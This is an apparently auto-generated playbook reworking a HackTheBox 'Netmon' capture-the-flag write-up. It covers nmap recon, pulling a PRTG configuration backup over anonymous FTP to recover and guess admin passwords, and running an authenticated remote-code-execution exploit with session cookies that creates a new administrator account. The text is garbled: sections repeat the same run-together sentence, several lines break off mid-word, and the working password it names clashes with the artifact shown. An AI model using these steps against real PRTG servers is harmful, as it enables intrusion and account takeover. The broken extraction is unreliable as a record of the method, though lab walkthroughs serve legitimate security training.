# Recon

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D47FBCD179FA2BD4`
> Repository: Adamkadaban/CTFs
> Original path: 3.Boxes/HackTheBox/Netmon/README.md
> Source: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/HackTheBox/Netmon/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** CTFs
**Difficulty:** 

## Description

nmap -sC -sV Netmon.nmap We also have a web server running Indy httpd We also have smb running

## Concept

nmap -sC -sV Netmon.nmap We also have a web server running Indy httpd We also have smb running

## Objective

Reproduce the documented solution for Recon and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- nmap
- PRTG
- privesc

## Tools

nmap, python, file, radare2

## Phases

### analysis: nmap

nmap -sC -sV Netmon.nmap We also have a web server running Indy httpd We also have smb running

**Expected:** Starting Nmap 7.80 ( https://nmap.org ) at 2020-11-22 02:53 EST
Nmap scan report for {target_ip}
Host is up (0.049s latency).
Not shown: 995 closed ports
PORT    STATE SERVICE      VERSION
21/tcp  open  ftp          Microsoft ftpd
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
| 02-02-19  11:18PM                 1024 .rnd
| 02-25-19  09:15PM                 inetpub
| 07-16-16  08:18AM                 PerfLogs
| 02-25-19  09:56PM                 Program Files
| 02-02-19  11:28PM                 Program Files (x86)
| 02-03-19  07:08AM                 Users
|_02-25-19  10:49PM                 Windows
| ftp-syst: 
|_  SYST: Windows_NT
80/tcp  open  http         Indy httpd 18.1.37.13946 (Paessler PRTG bandwidth monitor)
|_http-server-header: PRTG/18.1.37.13946
| http-title: Welcome | PRTG Network Monitor (NETMON)
|_Requested resource was /index.htm
|_http-trane-info: Problem with XML parsing of /evox/about
135/tcp open  msrpc        Microsoft Windows R

### analysis: PRTG

I did some digging and found this reddit post, which explains that old version of PRTG store credentials in plaintext at C:\ProgramData\Paessler\PRTG Network Monitor\PRTG Configuration.old.bak Downloading that file on the ftp server and runnning get on it will give us a file, which when examined a bit gives us this: Password: <REDACTED_SECRET> Unfortunately, this password didn't work so I tried out a couple other years for the password PrTg@dmin2019 worked Strangely it didn't work for me at first an

Documented artifact:

            
	      
	      PrTg@dmin2018

### privilege_escalation: privesc

Now that we have the login credentials, I remembered that searchsploit had a module for authenticated remote code execution For some reason the one on my computer wasn't working, so I ended up copying the code from here to exploit.sh It turns out we have to have some cookie information for the exploit to work. I just went into the network section of inspect element to get it. Here's the complete command: ./exploit.sh -u http://{target_ip} -c "_ga=GA1.4.1911846024.1606031704; _gid=GA1.4.66769185

**Expected:** [*] file created 
 [*] sending notification wait....

 [*] adding a new user 'pentest' with password 'P3nT3st' 
 [*] sending notification wait....

 [*] adding a user pentest to the administrators group 
 [*] sending notification wait....

 [*] exploit completed new user 'pentest' with password 'P3nT3st!' created have fun!

## Source

- Repository: `Adamkadaban/CTFs`
- Path: `3.Boxes/HackTheBox/Netmon/README.md`
- Commit: `ea683463e77d8867fb31dae4cb4fa6dd3da68852`
- URL: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/HackTheBox/Netmon/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
